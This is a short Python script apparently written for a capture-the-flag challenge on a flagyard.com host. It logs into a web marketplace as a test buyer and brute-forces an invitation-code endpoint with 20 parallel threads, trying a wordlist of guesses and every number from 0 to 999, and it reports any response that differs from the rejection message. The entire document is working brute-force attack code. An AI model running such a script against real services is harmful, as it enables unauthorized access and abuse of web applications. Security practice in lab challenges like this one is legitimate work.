import requests, itertools, string, sys
from concurrent.futures import ThreadPoolExecutor

BASE = "http://k23cb3ed9be5ca4145b79cab0f5dab33a.playat.flagyard.com"
s = requests.Session()
# login as our known buyer
r = s.post(f"{BASE}/login/buyer", json={"username":"testbuyer1","password":"pass1234"}, timeout=15)

BASELINE = None

def try_code(code):
    try:
        r = s.post(f"{BASE}/buyer/invite", json={"invitation": code}, timeout=10)
        return code, r.status_code, r.text.strip()
    except Exception as e:
        return code, "EXC", str(e)[:60]

candidates = []
words = ["flag","admin","seller","buyer","invite","invitation","welcome","code","test",
         "nosj","NOSJ","cncc","cncc2026","CNCC2026","firstmanstanding","first-man-standing",
         "marketplace","ecommerce","e-commerce","market","shop","letmein","VIP","vip",
         "premium","gold","member","access","open","sesame","password","secret",
         "0000","1234","12345","123456","0","1","invited","approved","member1"]
candidates.extend(words)
candidates.extend([str(i) for i in range(0,1000)])
candidates.extend([w.upper() for w in words])

results = []
with ThreadPoolExecutor(max_workers=20) as ex:
    for code, status, text in ex.map(try_code, candidates):
        if "Invalid invitation code" not in text:
            results.append((code, status, text))
            print("ANOMALY:", code, status, text)

print("done, anomalies:", len(results))
